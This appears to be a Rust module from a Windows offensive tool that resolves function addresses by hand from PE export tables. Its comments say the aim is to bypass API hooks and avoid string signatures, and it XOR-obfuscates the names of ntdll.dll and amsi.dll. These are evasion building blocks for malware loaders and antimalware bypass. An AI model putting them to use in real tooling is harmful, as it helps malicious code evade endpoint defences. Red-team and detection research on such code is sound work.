use windows_sys::Win32::System::LibraryLoader::GetModuleHandleA;
use std::ptr::null_mut;

#[allow(dead_code)]
pub unsafe fn get_module_base_by_hash(_module_hash: u32) -> *mut u8 {
    // Current hacky version, better one would walk PEB
    null_mut()
}

/// Manually parses the export directory of a module to find a function's address.
/// This bypasses GetProcAddress hooks and clears static string signatures.
pub unsafe fn get_proc_address_manual(module_base: *mut u8, func_name: &str) -> Option<*mut u8> {
    if module_base.is_null() { return None; }
    let base = module_base as usize;
    
    // PE Headers
    let dos_header = base as *const u8;
    if *dos_header != 0x4d || *dos_header.add(1) != 0x5a { return None; }
    
    let nt_off = *( (base + 0x3c) as *const u32) as usize;
    let nt_headers = base + nt_off;
    
    // IMAGE_EXPORT_DIRECTORY RVA/Size at Offset 136 in NT64 Opt Header
    let export_dir_rva = *( (nt_headers + 136) as *const u32) as usize;
    let export_dir_size = *( (nt_headers + 140) as *const u32) as usize;
    if export_dir_rva == 0 { return None; }
    
    let export_dir = base + export_dir_rva;
    
    let num_names = *( (export_dir + 24) as *const u32) as usize;
    let func_ptrs_rva = *( (export_dir + 28) as *const u32) as usize;
    let name_ptrs_rva = *( (export_dir + 32) as *const u32) as usize;
    let ord_ptrs_rva  = *( (export_dir + 36) as *const u32) as usize;
    
    for i in 0..num_names {
        let name_rva = *( (base + name_ptrs_rva + i * 4) as *const u32) as usize;
        let name_ptr = (base + name_rva) as *const i8;
        
        if is_match(name_ptr, func_name) {
            let ord = *( (base + ord_ptrs_rva + i * 2) as *const u16) as usize;
            let func_rva = *( (base + func_ptrs_rva + ord * 4) as *const u32) as usize;
            
            // Forwarding check: if RVA is within the export directory range, it's a string
            if func_rva >= export_dir_rva && func_rva < export_dir_rva + export_dir_size {
                return None; 
            }
            
            return Some((base + func_rva) as *mut u8);
        }
    }
    
    None
}

unsafe fn is_match(raw_ptr: *const i8, target: &str) -> bool {
    let mut i = 0;
    let target_bytes = target.as_bytes();
    loop {
        let b = *raw_ptr.add(i) as u8;
        if i == target_bytes.len() {
            return b == 0; // Match if target ends and raw is null
        }
        if b == 0 || b != target_bytes[i] {
            return false;
        }
        i += 1;
    }
}

/// Helper to get NTDLL base without suspicious strings
pub unsafe fn get_ntdll_base() -> *mut u8 {
    let name = crate::xor_str!("ntdll.dll", 0x42).decrypt_bytes(0x42);
    windows_sys::Win32::System::LibraryLoader::GetModuleHandleA(name.as_ptr()) as _
}

pub unsafe fn get_amsi_base() -> *mut u8 {
    let name = crate::xor_str!("amsi.dll", 0x13).decrypt_bytes(0x13);
    windows_sys::Win32::System::LibraryLoader::GetModuleHandleA(name.as_ptr()) as _
}
